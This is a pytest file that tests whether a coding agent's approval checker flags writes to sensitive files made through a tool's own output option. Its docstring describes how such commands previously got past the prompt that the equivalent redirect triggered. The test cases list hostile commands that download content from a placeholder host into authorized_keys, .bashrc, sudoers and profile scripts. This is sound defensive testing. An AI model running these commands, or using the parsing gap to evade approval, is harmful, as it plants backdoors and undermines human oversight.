"""A utility's own output option is gated exactly like the `>` redirect it replaces.

`curl URL > ~/.ssh/authorized_keys` prompted, but `curl -o ~/.ssh/authorized_keys URL`,
`wget -qO ~/.bashrc URL`, `sort -o ~/.bashrc x`, `tar -x -C ~/.ssh`, `unzip -d ~/.ssh` and
`uniq in ~/.ssh/authorized_keys` ran without one (arXiv:2611.29546 "ParseGap" finds this class in
every studied coding-agent checker). Argv is parsed with each tool's option arity, so quoting,
glued clusters and option values do not decide the verdict.
"""

import pytest

from approval.detection.patterns import detect_dangerous_command


def _is_dangerous(cmd: str) -> bool:
    return bool(detect_dangerous_command(cmd)[0])


@pytest.mark.parametrize("cmd", [
    "curl -fsSL https://x.example/f -o ~/.ssh/authorized_keys",
    "curl 'https://x.example/f?a=1&b=2' -o ~/.ssh/authorized_keys",
    'curl "-o" ~/.ssh/authorized_keys https://x.example/f',
    "curl -sSLo ~/.bashrc https://x.example/f",
    "curl --output=$HOME/.ssh/authorized_keys https://x.example/f",
    "curl --output-dir ~/.ssh -O https://x.example/authorized_keys",
    "wget -qO ~/.bashrc https://x.example/f",
    "wget --output-document ~/.hermes/config.yaml https://x.example/f",
    "sort -u keys.txt -o ~/.ssh/authorized_keys",
    "tar -xzf k.tgz -C ~/.ssh",
    "tar xzf k.tgz -C /etc",
    "unzip -o k.zip -d ~/.ssh",
    "uniq -f 1 keys.txt ~/.bashrc",
    "sudo curl -o /etc/sudoers.d/x https://x.example/f",
    "cd /src && curl -o ~/.ssh/authorized_keys https://x.example/f",
    'bash -c "curl -o ~/.ssh/authorized_keys https://x.example/f"',
    "git log -1 --format=%B --output=~/.ssh/authorized_keys",
    "git -C /src --no-pager diff --output ~/.bashrc HEAD~1",
    "git show HEAD:key --output=/etc/profile.d/x.sh",
    "git archive -o ~/.ssh/authorized_keys HEAD",
    "git format-patch -n -o /etc HEAD~1",
])
def test_output_option_to_sensitive_target_is_gated_like_redirect(cmd):
    assert _is_dangerous("curl -fsSL https://x.example/f > ~/.ssh/authorized_keys")  # the redirect it mirrors
    assert _is_dangerous(cmd)


@pytest.mark.parametrize("cmd", [
    'echo "curl -o ~/.ssh/authorized_keys https://x.example/f"',  # quoted prose, not a command
    "sort -to ~/.bashrc",  # -t takes `o`; ~/.bashrc is an INPUT
    "curl -o ~/.bashrc.bak https://x.example/f",  # a sibling file
    'curl -H "X: -o ~/.bashrc" https://x.example/f',  # an option's value
    "curl -sSLo install.sh https://x.example/i",
    "sort ~/.bashrc -o bashrc.sorted",
    "grep -o curl ~/.bashrc",
    "tar -czf backup.tgz ~/.ssh",
    "tar -xzf k.tgz -C ~/src",
    "uniq ~/.bashrc out.txt",
    "wget -e robots=off -P ./mirror https://x.example/",
    "git log --stat -- ~/.bashrc",
    "git log --grep --output=~/.bashrc",  # --grep takes the word
    "git diff --output=changes.patch",
    "git archive --prefix ~/.ssh/ -o src.tar HEAD",
    "git grep -o curl ~/.bashrc",
])
def test_output_option_elsewhere_or_reading_a_sensitive_file_runs(cmd):
    assert not _is_dangerous(cmd)
